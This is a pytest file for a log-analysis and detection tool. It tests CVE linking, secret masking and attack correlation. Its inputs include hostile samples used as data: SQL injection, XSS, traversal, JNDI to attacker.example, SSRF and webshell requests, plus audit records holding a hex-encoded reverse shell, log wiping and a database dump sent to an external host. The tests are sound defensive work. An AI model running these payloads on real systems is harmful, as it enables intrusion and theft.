from pathlib import Path

import pytest

from cyberlens.eval import run_eval
from cyberlens.kb import KnowledgeBase, KnowledgeBaseError
from cyberlens.options import PipelineOptions
from cyberlens.pipeline import analyze_text
from cyberlens.report import render_html
from cyberlens.schema import EventType, FindingStatus
from cyberlens.t2_ner import extract_entities
from cyberlens.t3_slots import extract_product_version_slots
from cyberlens.t6_explain import unsupported_claims


def test_no_cve_hallucination():
    result = analyze_text("Apache/2.4.49 (Unix) configured")
    kb = KnowledgeBase()
    for finding in result.findings:
        for c in finding.candidate_cves:
            assert kb.known_cve(c.cve_id)
        allowed = {c.cve_id.upper() for c in finding.candidate_cves}
        assert unsupported_claims(finding.explanation, allowed, set()) == []


def test_auth_failure_normalization():
    result = analyze_text(
        "Aug 11 13:21 sshd[1245]: Failed password for admin from 192.168.1.10 port 55231"
    )
    assert result.events[0].event_type == EventType.AUTHENTICATION_FAILURE
    types = {e.type for e in result.events[0].entities}
    assert "ip" in types
    assert "username" in types
    for e in result.events[0].entities:
        assert result.events[0].raw_text[e.start : e.end] == e.text


def test_apache_path_to_known_cve():
    result = analyze_text("Apache/2.4.49 (Unix) configured -- resuming normal operations")
    ids = [c.cve_id for c in result.findings[0].candidate_cves]
    assert "CVE-2021-41773" in ids or "CVE-2021-42013" in ids
    assert result.findings[0].status in {FindingStatus.CANDIDATE, FindingStatus.CONFIRMED}


def test_unresolved_product_does_not_invent_cve():
    result = analyze_text("cron[8]: (root) CMD (/usr/lib/sysstat/sa1)")
    assert result.findings[0].candidate_cves == []
    assert result.findings[0].selected_candidate is None
    assert result.findings[0].status == FindingStatus.INSUFFICIENT


def test_os_and_version_slots():
    text = "Apache/2.4.49 (Unix) OpenSSL/1.1.1 configured"
    ents = extract_product_version_slots(text, extract_entities(text))
    types = {e.type for e in ents}
    assert "os" in types
    assert "software" in types
    assert "version" in types


def test_reproducibility_hash():
    a = analyze_text("nginx/1.4.0 running on host web01")
    b = analyze_text("nginx/1.4.0 running on host web01")
    assert a.input_sha256 == b.input_sha256
    assert len(a.input_sha256) == 64


def test_html_report_contains_marks():
    result = analyze_text("Failed password for admin from 10.0.0.8 port 22")
    html = render_html(result, "test")
    assert "<mark" in html
    assert "AUTHENTICATION_FAILURE" in html


def test_eval_reports_all_tasks():
    report = run_eval()
    assert "metrics" in report
    for corpus in ("template_test", "real_validation"):
        m = report["metrics"][corpus]
        for key in ("T1_normalization", "T2_ner", "T3_slots", "T4_linking", "T5_ranking", "T6_explanation"):
            assert key in m
    assert report["splits"]["real_validation"]["d1"] >= 1
    assert report["error_taxonomy_real"] is not None


def test_eval_ablation_smoke():
    report = run_eval(ablation=True)
    assert "ablations_real" in report
    assert "baseline" in report["ablations_real"]
    assert "no_linking" in report["ablations_real"]


def test_kb_unavailable_warning(tmp_path: Path):
    empty = tmp_path / "data"
    empty.mkdir()
    result = analyze_text("Apache/2.4.49 configured", data_dir=empty)
    assert any("Vulnerability intelligence unavailable" in w for w in result.warnings)
    assert result.findings[0].candidate_cves == []


def test_kb_missing_raises_on_direct_init(tmp_path: Path):
    with pytest.raises(KnowledgeBaseError):
        KnowledgeBase(tmp_path / "missing")


def test_ner_incomplete_warning():
    # Line mentions nginx but we use a mangled form that may miss software entity in edge cases
    result = analyze_text("nginx/1.4.0 running on host web01")
    assert result.events[0].entities  # should extract nginx
    # Ablation: skip linking should still analyze
    result2 = analyze_text(
        "Apache/2.4.49 configured",
        options=PipelineOptions(skip_linking=True),
    )
    assert result2.events[0].product_links == []


def test_sample_file_offline():
    sample = Path(__file__).resolve().parents[1] / "data" / "samples" / "sample_syslog.txt"
    from cyberlens.pipeline import analyze_file

    result = analyze_file(sample)
    kb = KnowledgeBase()
    assert result.events
    for finding in result.findings:
        for c in finding.candidate_cves:
            assert kb.known_cve(c.cve_id)


def test_real_validation_files_exist():
    real = Path(__file__).resolve().parents[1] / "data" / "datasets" / "real"
    for name in (
        "d1_normalization.jsonl",
        "d2_ner.jsonl",
        "d3_linking.jsonl",
        "d4_ranking.jsonl",
        "d5_faithfulness.jsonl",
    ):
        assert (real / name).exists()


def test_t5_ltr_and_bm25_rankers():
    res_bm25 = analyze_text(
        "Apache/2.4.49 (Unix) configured",
        options=PipelineOptions(ranker="bm25"),
    )
    res_ltr = analyze_text(
        "Apache/2.4.49 (Unix) configured",
        options=PipelineOptions(ranker="ltr"),
    )
    assert res_bm25.findings[0].candidate_cves
    assert res_ltr.findings[0].candidate_cves
    assert res_bm25.model_versions["t5"].startswith("t5-bm25")
    assert res_ltr.model_versions["t5"].startswith("t5-ltr")


def test_webapp_routes(tmp_path: Path):
    from cyberlens.webapp import create_app

    app = create_app(db_path=tmp_path / "runs.db")
    client = app.test_client()

    r_get = client.get("/")
    assert r_get.status_code == 200
    assert b"CyberLens Analyst" in r_get.data

    r_post = client.post("/", data={"log": "Apache/2.4.49 (Unix) configured"})
    assert r_post.status_code == 200
    assert b"CVE-2021-41773" in r_post.data or b"CVE-2021-42013" in r_post.data
    assert r_post.data.count(b"<!doctype html>") + r_post.data.count(b"<!DOCTYPE html>") == 1

    r_api = client.post("/api/analyze", json={"text": "OpenSSL 1.0.1f server banner detected"})
    assert r_api.status_code == 200
    payload = r_api.get_json()
    assert payload["events"]
    assert payload["findings"]


def test_nvd_sync_mapper():
    import importlib.util

    script = Path(__file__).resolve().parents[1] / "scripts" / "sync_nvd_cves.py"
    spec = importlib.util.spec_from_file_location("sync_nvd_cves", script)
    assert spec and spec.loader
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)

    sample_item = {
        "cve": {
            "id": "CVE-2099-0001",
            "descriptions": [{"lang": "en", "value": "Example flaw in Apache 2.4.49"}],
            "metrics": {
                "cvssMetricV31": [{"cvssData": {"baseScore": 8.1, "baseSeverity": "HIGH"}}]
            },
            "weaknesses": [{"description": [{"value": "CWE-22"}]}],
            "configurations": [],
        }
    }
    rec = mod._map_cve(sample_item, "apache_http_server")
    assert rec["cve_id"] == "CVE-2099-0001"
    assert rec["severity"] == "HIGH"
    assert rec["cvss"] == 8.1
    assert rec["cwe"] == "CWE-22"
    assert "2.4.49" in rec["affected_versions"]


def test_t2_version_provenance_and_crf_spans():
    res_auto = analyze_text("Apache/2.4.49 (Unix) configured")
    assert res_auto.model_versions["t2"].startswith("t2-regex")

    res_crf = analyze_text(
        "Apache/2.4.49 (Unix) configured",
        options=PipelineOptions(ner_backend="crf"),
    )
    assert res_crf.model_versions["t2"].startswith("t2-crf")
    types = {e.type for e in res_crf.events[0].entities}
    assert "software" in types
    assert "version" in types


def test_sshd_without_version_emits_no_cve():
    result = analyze_text(
        "Aug 11 13:21 sshd[1245]: Failed password for admin from 192.168.1.10 port 55231"
    )
    ids = [c.cve_id for c in result.findings[0].candidate_cves]
    assert "CVE-2023-38408" not in ids
    assert ids == []
    assert result.findings[0].selected_candidate is None


def test_openssh_version_still_ranks_enumeration_cve():
    result = analyze_text("OpenSSH_7.7 server listening")
    ids = [c.cve_id for c in result.findings[0].candidate_cves]
    assert "CVE-2018-15473" in ids
    assert "CVE-2023-38408" not in ids


def test_url_decoded_attacks_alert_without_cve():
    cases = [
        (
            '203.0.113.10 - - [20/Dec/2026:12:33:10 +0530] "GET /products?id=1\'+OR+\'1\'=\'1 HTTP/1.1" 500 7684 "-" "python-requests/2.31"',
            "sqli",
        ),
        (
            '203.0.113.10 - - [20/Dec/2026:12:33:18 +0530] "GET /products?id=1%27%3B+DROP+TABLE+users-- HTTP/1.1" 500 3463 "-" "python-requests/2.31"',
            "sqli",
        ),
        (
            '203.0.113.22 - - [20/Dec/2026:15:00:15 +0530] "GET /search?q=%3Cimg+src%3Dx+onerror%3Dalert(1)%3E HTTP/1.1" 200 1947 "-" "python-requests/2.31"',
            "xss",
        ),
        (
            '203.0.113.31 - - [20/Dec/2026:12:19:09 +0530] "GET /download?file=..%2F..%2F..%2Fetc%2Fpasswd HTTP/1.1" 200 6081 "-" "python-requests/2.31"',
            "traversal",
        ),
        (
            '203.0.113.57 - - [20/Dec/2026:13:23:14 +0530] "GET /ping?host=127.0.0.1|whoami HTTP/1.1" 200 559 "-" "python-requests/2.31"',
            "command_injection",
        ),
        (
            '203.0.113.88 - - [20/Dec/2026:11:27:40 +0530] "GET / HTTP/1.1" 200 4306 "-" "${jndi:ldap://attacker.example/a}"',
            "jndi",
        ),
    ]
    for line, kind in cases:
        result = analyze_text(line)
        kinds = {a.kind for a in result.events[0].attacks}
        assert kind in kinds, (line, kinds)
        assert result.findings[0].status == FindingStatus.ALERT
        assert result.findings[0].candidate_cves == []
        assert any("Attack pattern detected" in w for w in result.warnings)


def test_benign_search_and_union_path_are_not_sqli():
    benign = [
        '192.0.2.66 - - [20/Dec/2026:09:49:46 +0530] "GET /search?q=select+a+laptop HTTP/1.1" 200 2925 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"',
        '192.0.2.13 - - [20/Dec/2026:13:27:05 +0530] "GET /blog/union-of-student-clubs HTTP/1.1" 200 953 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"',
        '192.0.2.17 - - [20/Dec/2026:13:54:18 +0530] "GET /docs/script-writing-guide HTTP/1.1" 200 5006 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"',
        '192.0.2.51 - - [20/Dec/2026:08:00:37 +0530] "GET /static/app.js HTTP/1.1" 200 2032 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"',
    ]
    for line in benign:
        result = analyze_text(line)
        assert result.events[0].attacks == [], line


def test_cli_analyze_flags(tmp_path: Path, capsys):
    from cyberlens.cli import main

    sample = tmp_path / "log.txt"
    sample.write_text("Apache/2.4.49 (Unix) configured\n", encoding="utf-8")
    rc = main(["analyze", str(sample), "--ner-backend", "regex", "--ranker", "bm25", "--json"])
    assert rc == 0
    import json

    out = json.loads(capsys.readouterr().out)
    assert out["model_versions"]["t2"].startswith("t2-regex")
    assert out["model_versions"]["t5"].startswith("t5-bm25")
    assert out["findings"][0]["candidate_cves"]


def test_http_protocol_and_user_agent_are_not_server_products():
    line = (
        '192.0.2.51 - - [20/Dec/2026:08:00:37 +0530] "GET /static/app.js HTTP/1.1" '
        '200 2032 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"'
    )
    result = analyze_text(line)
    event = result.events[0]
    assert event.event_type == EventType.NETWORK_CONNECTION
    mentions = {p.mention.lower() for p in event.product_links}
    assert "http" not in mentions
    assert "mozilla" not in mentions
    assert "nt" not in mentions
    assert all(p.version != "1.1" for p in event.product_links)
    assert not any(
        e.type in {"software", "version", "os"} and e.text.lower() in {"http", "mozilla", "windows", "1.1", "5.0"}
        for e in event.entities
    )
    assert result.findings[0].candidate_cves == []


def test_php_extension_is_not_php_product():
    line = (
        '203.0.113.77 - - [20/Dec/2026:15:12:39 +0530] "GET /wp-login.php HTTP/1.1" '
        '404 3970 "-" "Nikto/2.5.0"'
    )
    result = analyze_text(line)
    ids = [c.cve_id for c in result.findings[0].candidate_cves]
    assert "CVE-2012-1823" not in ids
    assert all((p.product_id or "") != "php" for p in result.events[0].product_links)


def test_apache_error_timestamp_keeps_logged_year():
    from cyberlens.log_context import parse_log_context

    ctx = parse_log_context(
        "[Mon Jan 24 04:36:57.123456 2022] [php7:error] [pid 1] [client 172.19.131.174:1] script"
    )
    assert ctx.timestamp is not None
    assert ctx.timestamp.year == 2022
    assert ctx.timestamp.hour == 4
    eta = parse_log_context(
        "guesses: 1  time: 0:00:37:09 100.00% (ETA: Mon Jan 24 04:36:57 2022)  c/s: 448"
    )
    assert eta.timestamp is not None
    assert eta.timestamp.year == 2022


def test_unsure_app_line_is_unresolved():
    result = analyze_text("2026-12-20 08:16:45 INFO app: user_id=192 action=view_profile status=success")
    assert result.events[0].event_type == EventType.UNRESOLVED


def test_firewall_invalid_credentials_stays_auth_failure():
    result = analyze_text("firewall: invalid credentials from 172.16.0.4")
    assert result.events[0].event_type == EventType.AUTHENTICATION_FAILURE


def test_dummy_correlation_and_masked_report(capsys):
    from cyberlens.cli import main
    from cyberlens.report import render_html

    sample = Path(__file__).resolve().parents[1] / "data" / "samples" / "dummy_logs.txt"
    from cyberlens.pipeline import analyze_file

    result = analyze_file(sample)
    kinds = {c.kind for c in result.correlations}
    assert "brute_force" in kinds
    assert "port_scan" in kinds
    assert "enumeration" in kinds
    get = next(e for e in result.events if "/static/app.js" in e.raw_text and " 200 " in e.raw_text)
    assert get.event_type != EventType.AUTHENTICATION_FAILURE
    assert all(
        p.product_id != "apache_http_server" or p.version != "1.1"
        for e in result.events
        for p in e.product_links
    )
    html = render_html(result, "dummy")
    assert "Summary" in html
    assert "Correlated activity" in html
    assert "DummyPass123" not in html
    assert "password=********" in html
    assert "benign lines hidden" in html

    rc = main(["analyze", str(sample)])
    assert rc == 0
    out = capsys.readouterr().out
    assert "Summary" in out
    assert "brute_force" in out
    assert "port_scan" in out
    assert "DummyPass123" not in out
    assert "password=********" in out
    assert "GET /static/app.js" not in out
    assert "PWD=/home/ubuntu" in out
    assert "grouped=" in out


def test_auditd_join_hex_decode_and_command_rules():
    text = "\n".join(
        [
            'node=app02 type=SYSCALL msg=audit(1797974900.000:48006): arch=c000003e syscall=59 success=yes exit=0 ppid=8968 pid=8975 auid=1010 uid=1010 gid=1010 euid=1010 tty=(none) comm="bash" exe="/usr/bin/bash" key="exec"',
            'node=app02 type=EXECVE msg=audit(1797974900.000:48006): argc=3 a0="bash" a1="-c" a2=62617368202D69203E26202F6465762F7463702F3139382E35312E3130302E37372F3434343420303E2631',
            'node=app02 type=SYSCALL msg=audit(1797975540.000:48009): arch=c000003e syscall=59 success=yes exit=0 ppid=11806 pid=11813 auid=1010 uid=0 gid=0 euid=0 tty=(none) comm="truncate" exe="/usr/bin/truncate" key="exec"',
            'node=app02 type=EXECVE msg=audit(1797975540.000:48009): argc=4 a0="truncate" a1="-s" a2="0" a3="/var/log/auth.log"',
            'node=db01 type=SYSCALL msg=audit(1798047840.000:48010): arch=c000003e syscall=59 success=yes exit=0 ppid=28288 pid=28295 auid=1003 uid=1003 gid=1003 euid=1003 tty=(none) comm="mysqldump" exe="/usr/bin/mysqldump" key="exec"',
            'node=db01 type=EXECVE msg=audit(1798047840.000:48010): argc=4 a0="mysqldump" a1="--all-databases" a2="-r" a3="/dev/shm/q4.sql"',
        ]
    )
    result = analyze_text(text)
    kinds = {a.kind for e in result.events for a in e.attacks}
    assert "reverse_shell" in kinds
    assert "log_tampering" in kinds
    assert "exfiltration" in kinds
    assert all(f.status == FindingStatus.ALERT for f in result.findings)


def test_host_behaviour_rules():
    lines = [
        "Dec 23 03:01:10 app02 sudo: deploy : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/vim -c :!/bin/sh",
        "Dec 23 03:01:50 app02 useradd[26402]: new user: name=sysupd, UID=0, GID=0, home=/home/sysupd, shell=/bin/sh",
        "Dec 23 03:05:01 app02 CRON[17505]: (root) CMD (/tmp/.cache-upd >/dev/null 2>&1)",
        "Dec 23 03:09:20 app02 systemd[3901]: Stopped Security Auditing Service.",
        "Dec 23 00:17:01 app02 CRON[27162]: (root) CMD (cd / && run-parts --report /etc/cron.hourly)",
        "Dec 23 11:12:01 app02 useradd[16664]: new user: name=svc_monitoring, UID=1020, GID=1020, home=/home/svc_monitoring, shell=/bin/bash",
    ]
    result = analyze_text("\n".join(lines))
    kinds = [{a.kind for a in e.attacks} for e in result.events]
    assert "privilege_escalation" in kinds[0]
    assert "uid0_account" in kinds[1]
    assert "persistence" in kinds[2]
    assert "defense_evasion" in kinds[3]
    assert result.events[4].attacks == []
    assert result.events[5].attacks == []


def test_web_normalisation_and_passwd_path():
    cases = [
        (
            '192.0.2.233 - - [23/Dec/2026:14:08:00 +0530] "GET /api/v2/orders?id=5/**/uNiOn/**/sElEcT/**/null,version()-- HTTP/1.1" 200 1 "-" "Mozilla/5.0"',
            "sqli",
        ),
        (
            '192.0.2.233 - - [23/Dec/2026:14:09:22 +0530] "GET /api/v2/orders?id=5%20AND%20SLEEP(5) HTTP/1.1" 200 1 "-" "Mozilla/5.0"',
            "sqli",
        ),
        (
            '192.0.2.233 - - [23/Dec/2026:14:15:00 +0530] "GET /api/v2/session HTTP/1.1" 401 1 "-" "${${lower:j}ndi:ldap://attacker.example/x}"',
            "jndi",
        ),
        (
            '203.0.113.31 - - [20/Dec/2026:12:19:09 +0530] "GET /download?file=..%2F..%2F..%2Fetc%2Fpasswd HTTP/1.1" 200 1 "-" "Mozilla/5.0"',
            "traversal",
        ),
    ]
    for line, kind in cases:
        result = analyze_text(line)
        assert kind in {a.kind for a in result.events[0].attacks}, line
    benign = analyze_text(
        '10.20.4.113 - - [23/Dec/2026:08:56:45 +0530] "GET /docs/etc/passwd-policy HTTP/1.1" 200 3500 "-" "Mozilla/5.0"'
    )
    assert benign.events[0].attacks == []


def test_slow_brute_force_and_lateral_movement():
    fails = [
        f"Dec 23 {hour:02d}:{minute:02d}:00 db01 sshd[1]: Failed password for root from 198.51.100.140 port 33000 ssh2"
        for hour, minute in (
            (5, 10), (5, 33), (5, 56), (6, 19), (6, 42),
            (7, 5), (7, 28), (7, 51), (8, 14), (8, 37),
        )
    ]
    slow = analyze_text("\n".join(fails))
    assert any(c.kind == "brute_force" and c.source_ip == "198.51.100.140" for c in slow.correlations)

    lateral = "\n".join(
        [
            "Dec 23 02:41:00 bastion01 sshd[2346]: Failed password for rmehta from 203.0.113.201 port 41000 ssh2",
            "Dec 23 02:41:47 bastion01 sshd[16846]: Failed password for akumar from 203.0.113.201 port 41001 ssh2",
            "Dec 23 02:42:34 bastion01 sshd[20741]: Failed password for pnair from 203.0.113.201 port 41002 ssh2",
            "Dec 23 02:43:21 bastion01 sshd[17163]: Failed password for deploy from 203.0.113.201 port 41003 ssh2",
            "Dec 23 02:44:08 bastion01 sshd[6886]: Failed password for invalid user jsingh from 203.0.113.201 port 41004 ssh2",
            "Dec 23 02:52:08 bastion01 sshd[3523]: Accepted password for deploy from 203.0.113.201 port 41990 ssh2",
            "Dec 23 02:52:09 bastion01 sshd[3523]: pam_unix(sshd:session): session opened for user deploy(uid=1010) by (uid=0)",
            "Dec 23 02:55:30 app02 sshd[19066]: Accepted password for deploy from 10.20.0.4 port 52811 ssh2",
            "Dec 23 03:01:10 app02 sudo: deploy : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/vim -c :!/bin/sh",
        ]
    )
    moved = analyze_text(lateral)
    kinds = {c.kind for c in moved.correlations}
    assert "brute_force" in kinds
    assert "lateral_movement" in kinds
    lat = next(c for c in moved.correlations if c.kind == "lateral_movement")
    assert "deploy" in lat.summary
    assert "10.20.0.4" in lat.summary
    vim = next(e for e in moved.events if "vim -c" in e.raw_text)
    assert vim.event_id in lat.event_ids


def test_failed_login_does_not_imply_openssh_enum_cve():
    result = analyze_text(
        "Dec 23 02:44:08 bastion01 sshd[6886]: Failed password for invalid user jsingh from 203.0.113.201 port 41004 ssh2"
    )
    ids = [c.cve_id for c in result.findings[0].candidate_cves]
    assert "CVE-2018-15473" not in ids
    versioned = analyze_text("OpenSSH_7.7 server listening")
    assert "CVE-2018-15473" in [c.cve_id for c in versioned.findings[0].candidate_cves]


def test_bearer_mask_and_routine_sudo_hidden(capsys):
    from cyberlens.cli import main
    from cyberlens.report import render_html

    text = "\n".join(
        [
            "2026-12-23T16:22:09+05:30 app02 orderservice[2211]: DEBUG Authorization: Bearer DUMMYTOKEN.abc123.notreal",
            "Dec 23 01:05:36 bastion01 sudo: pnair : TTY=pts/2 ; PWD=/home/pnair ; USER=root ; COMMAND=/usr/bin/systemctl status nginx",
            "Dec 23 03:01:10 app02 sudo: deploy : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/vim -c :!/bin/sh",
        ]
    )
    result = analyze_text(text)
    html = render_html(result, "secrets")
    assert "DUMMYTOKEN" not in html
    assert "Authorization: Bearer ********" in html
    assert "systemctl status nginx" not in html
    assert "vim -c" in html

    sample = Path(__file__).resolve().parent / "_tmp_cli.log"
    # Use stdin-less temp file via analyze CLI on a written path in pytest tmp is easier:
    # fall through to main with a local file created beside the test via capsys only.
    import tempfile

    with tempfile.NamedTemporaryFile("w", encoding="utf-8", delete=False) as fh:
        fh.write(text)
        path = fh.name
    try:
        rc = main(["analyze", path])
        assert rc == 0
        out = capsys.readouterr().out
        assert "DUMMYTOKEN" not in out
        assert "Bearer ********" in out
        assert "systemctl status nginx" not in out
        assert "vim -c" in out
    finally:
        Path(path).unlink(missing_ok=True)


def test_service_account_shell_alerts_regardless_of_command():
    www = "\n".join(
        [
            'node=edge01 type=SYSCALL msg=audit(1798062480.000:71007): arch=c000003e syscall=59 success=yes exit=0 ppid=9596 pid=9603 auid=4294967295 uid=33 gid=33 euid=33 tty=(none) comm="uname" exe="/usr/bin/uname" key="exec"',
            'node=edge01 type=EXECVE msg=audit(1798062480.000:71007): argc=2 a0="uname" a1="-a"',
            'node=edge01 type=SYSCALL msg=audit(1798062540.000:71008): arch=c000003e syscall=59 success=yes exit=0 ppid=12243 pid=12250 auid=4294967295 uid=33 gid=33 euid=33 tty=(none) comm="sh" exe="/usr/bin/sh" key="exec"',
            'node=edge01 type=EXECVE msg=audit(1798062540.000:71008): argc=3 a0="sh" a1="-c" a2="echo hi"',
        ]
    )
    result = analyze_text(www)
    assert all("service_account_exec" in {a.kind for a in e.attacks} for e in result.events)
    ci = analyze_text(
        "\n".join(
            [
                'node=ci01 type=SYSCALL msg=audit(1798084200.000:71003): arch=c000003e syscall=59 success=yes exit=0 ppid=19026 pid=19033 auid=4294967295 uid=2010 gid=2010 euid=2010 tty=(none) comm="docker" exe="/usr/bin/docker" key="exec"',
                'node=ci01 type=EXECVE msg=audit(1798084200.000:71003): argc=8 a0="docker" a1="run" a2="--rm" a3="-v" a4="/home/runner/build:/src" a5="node:22" a6="npm" a7="test"',
            ]
        )
    )
    assert all(e.attacks == [] for e in ci.events)


def test_backup_transfer_is_not_exfiltration_but_external_dump_is():
    backup = "\n".join(
        [
            'node=files01 type=SYSCALL msg=audit(1798054200.000:71001): arch=c000003e syscall=59 success=yes exit=0 ppid=30742 pid=30749 auid=4294967295 uid=0 gid=0 euid=0 tty=(none) comm="mysqldump" exe="/usr/bin/mysqldump" key="exec"',
            'node=files01 type=EXECVE msg=audit(1798054200.000:71001): argc=4 a0="mysqldump" a1="inventory" a2="-r" a3="/backup/inventory.sql"',
            'node=files01 type=SYSCALL msg=audit(1798054440.000:71002): arch=c000003e syscall=59 success=yes exit=0 ppid=8894 pid=8901 auid=4294967295 uid=0 gid=0 euid=0 tty=(none) comm="scp" exe="/usr/bin/scp" key="exec"',
            'node=files01 type=EXECVE msg=audit(1798054440.000:71002): argc=3 a0="scp" a1="/backup/inventory.sql" a2="backup@10.40.0.50:/vault/"',
        ]
    )
    quiet = analyze_text(backup)
    assert all("exfiltration" not in {a.kind for a in e.attacks} for e in quiet.events)

    hostile = "\n".join(
        [
            'node=db01 type=SYSCALL msg=audit(1798047840.000:48010): arch=c000003e syscall=59 success=yes exit=0 ppid=28288 pid=28295 auid=1003 uid=1003 gid=1003 euid=1003 tty=(none) comm="mysqldump" exe="/usr/bin/mysqldump" key="exec"',
            'node=db01 type=EXECVE msg=audit(1798047840.000:48010): argc=4 a0="mysqldump" a1="--all-databases" a2="-r" a3="/dev/shm/q4.sql"',
            'node=db01 type=SYSCALL msg=audit(1798047940.000:48012): arch=c000003e syscall=59 success=yes exit=0 ppid=9284 pid=9291 auid=1003 uid=1003 gid=1003 euid=1003 tty=(none) comm="scp" exe="/usr/bin/scp" key="exec"',
            'node=db01 type=EXECVE msg=audit(1798047940.000:48012): argc=3 a0="scp" a1="/dev/shm/q4.sql.gz" a2="x@203.0.113.66:/tmp/"',
        ]
    )
    loud = analyze_text(hostile)
    assert all("exfiltration" in {a.kind for a in e.attacks} for e in loud.events)


def test_dns_tunnel_statistics():
    benign = "\n".join(
        f"Dec 24 00:{i:02d}:14 edge01 dnsmasq[611]: query[A] api.example.net from 10.40.5.204"
        for i in range(0, 20, 2)
    )
    quiet = analyze_text(benign)
    assert all(e.attacks == [] for e in quiet.events)
    tunnel = "\n".join(
        [
            f"Dec 24 02:10:{i:02d} edge01 dnsmasq[611]: query[TXT] "
            f"{'a1b2c3d4e5f6g7h8i9j0k' + f'{i:02d}'}xyzxyzxyzxyzxyzxyzxyz.t.exfil.example from 10.40.0.30"
            for i in range(0, 48, 6)
        ]
    )
    loud = analyze_text(tunnel)
    assert any(c.kind == "dns_tunnel" for c in loud.correlations)
    assert all("dns_tunnel" in {a.kind for a in e.attacks} for e in loud.events)


def test_baseline_flags_external_login_after_internal_history():
    lines = [
        f"Dec 24 00:{i:02d}:19 edge01 sshd[15978]: Accepted publickey for ljoseph from 10.40.9.28 port 44253 ssh2: ED25519 SHA256:dummy2229"
        for i in range(10, 20)
    ]
    lines.append(
        "Dec 24 02:06:00 files01 sshd[25407]: Accepted publickey for vsharma from 198.51.100.201 port 50444 ssh2: ED25519 SHA256:dummy0000"
    )
    # Need history on the same host for the unusual login score.
    lines = [
        f"Dec 24 01:{i:02d}:00 files01 sshd[1]: Accepted publickey for vsharma from 10.40.9.12 port 55000 ssh2: ED25519 SHA256:dummy1044"
        for i in range(10, 20)
    ] + [lines[-1]]
    result = analyze_text("\n".join(lines))
    last = result.events[-1]
    assert "unusual_login" in {a.kind for a in last.attacks}
    assert all("unusual_login" not in {a.kind for a in e.attacks} for e in result.events[:-1])


def test_sigma_web_rules_cover_ssti_ssrf_and_webshell():
    cases = [
        '203.0.113.150 - - [24/Dec/2026:03:12:00 +0530] "GET /render?tpl=%7B%7B7*7%7D%7D HTTP/1.1" 200 8117 "-" "Mozilla/5.0"',
        '203.0.113.150 - - [24/Dec/2026:03:12:53 +0530] "GET /fetch?url=http://169.254.169.254/latest/meta-data/iam/ HTTP/1.1" 200 14276 "-" "Mozilla/5.0"',
        '203.0.113.150 - - [24/Dec/2026:03:16:25 +0530] "GET /uploads/img_2041.php?c=uname+-a HTTP/1.1" 200 10958 "-" "Mozilla/5.0"',
    ]
    for line in cases:
        result = analyze_text(line)
        assert result.events[0].attacks, line
        assert result.findings[0].status == FindingStatus.ALERT


def test_linux_test3_context_dns_baseline_and_sigma():
    sample = Path(__file__).resolve().parents[1] / "data" / "samples" / "linux_test3_logs.txt"
    from cyberlens.pipeline import analyze_file

    result = analyze_file(sample)
    backup = [e for e in result.events if "mysqldump" in e.raw_text or "backup@10.40.0.50" in e.raw_text]
    assert backup
    assert all("exfiltration" not in {a.kind for a in e.attacks} for e in backup)
    www = [e for e in result.events if "uid=33" in e.raw_text or 'a0="python3"' in e.raw_text or 'a0="sh"' in e.raw_text]
    assert any("service_account_exec" in {a.kind for a in e.attacks} for e in www)
    assert any(c.kind == "dns_tunnel" for c in result.correlations)
    login = next(e for e in result.events if "198.51.100.201" in e.raw_text)
    assert "unusual_login" in {a.kind for a in login.attacks}
    ssti = next(e for e in result.events if "%7B%7B7*7%7D%7D" in e.raw_text)
    assert ssti.attacks
    docker_ci = next(e for e in result.events if 'a7="test"' in e.raw_text)
    assert docker_ci.attacks == []


def test_baseline_until_excludes_post_cutoff_logins_from_fit():
    history = [
        f"Jan 24 02:{i:02d}:00 files01 sshd[1]: Accepted publickey for vsharma from 10.40.9.12 port 55000 ssh2: ED25519 SHA256:dummy1044"
        for i in range(10, 20)
    ]
    # These later internal logins must not train the baseline when a cutoff is set.
    after = [
        f"Jan 24 04:{i:02d}:00 files01 sshd[1]: Accepted publickey for vsharma from 10.40.9.12 port 55000 ssh2: ED25519 SHA256:dummy1044"
        for i in range(10, 20)
    ]
    attack = "Jan 24 04:30:00 files01 sshd[25407]: Accepted publickey for vsharma from 198.51.100.201 port 50444 ssh2: ED25519 SHA256:dummy0000"
    result = analyze_text(
        "\n".join(history + after + [attack]),
        options=PipelineOptions(baseline_until="2026-01-24 03:01:00"),
    )
    assert "unusual_login" in {a.kind for a in result.events[-1].attacks}


def test_behavioural_scan_flags_404_burst_without_scanner_ua():
    lines = [
        f'203.0.113.44 - - [24/Jan/2022:03:57:{i:02d} +0000] "GET /probe-{i} HTTP/1.1" 404 12 "-" "Mozilla/5.0"'
        for i in range(12)
    ]
    result = analyze_text("\n".join(lines))
    assert any(c.kind == "enumeration" and c.source_ip == "203.0.113.44" for c in result.correlations)
    quiet = analyze_text(
        "\n".join(
            f'10.0.0.8 - - [24/Jan/2022:04:00:{i:02d} +0000] "GET /page-{i} HTTP/1.1" 200 12 "-" "Mozilla/5.0"'
            for i in range(20)
        )
    )
    assert not any(c.kind == "enumeration" for c in quiet.correlations)


def test_apache_error_log_groups_with_access_by_client_ip():
    access = [
        f'203.0.113.50 - - [24/Jan/2022:03:57:{i:02d} +0000] "GET /missing-{i} HTTP/1.1" 404 12 "-" "Mozilla/5.0"'
        for i in range(6)
    ]
    errors = [
        f"[Mon Jan 24 03:57:{i:02d}.100000 2022] [php7:error] [pid 1] [client 203.0.113.50:3600{i}] "
        f"script '/var/www/html/missing-{i}.php' not found or unable to stat"
        for i in range(6)
    ]
    result = analyze_text("\n".join(access + errors))
    assert any(c.kind == "enumeration" and c.source_ip == "203.0.113.50" for c in result.correlations)
    err = next(e for e in result.events if "script '" in e.raw_text)
    assert err.event_type == EventType.SERVICE_ERROR
    assert err.source_ip == "203.0.113.50"


def test_intranet_audit_su_and_shadow_sudo_are_detected():
    lines = [
        'type=USER_AUTH msg=audit(1642999060.603:2226): pid=27950 uid=33 auid=4294967295 ses=4294967295 msg=\'op=PAM:authentication acct="jhall" exe="/bin/su" hostname=? addr=? terminal=/dev/pts/1 res=success\'',
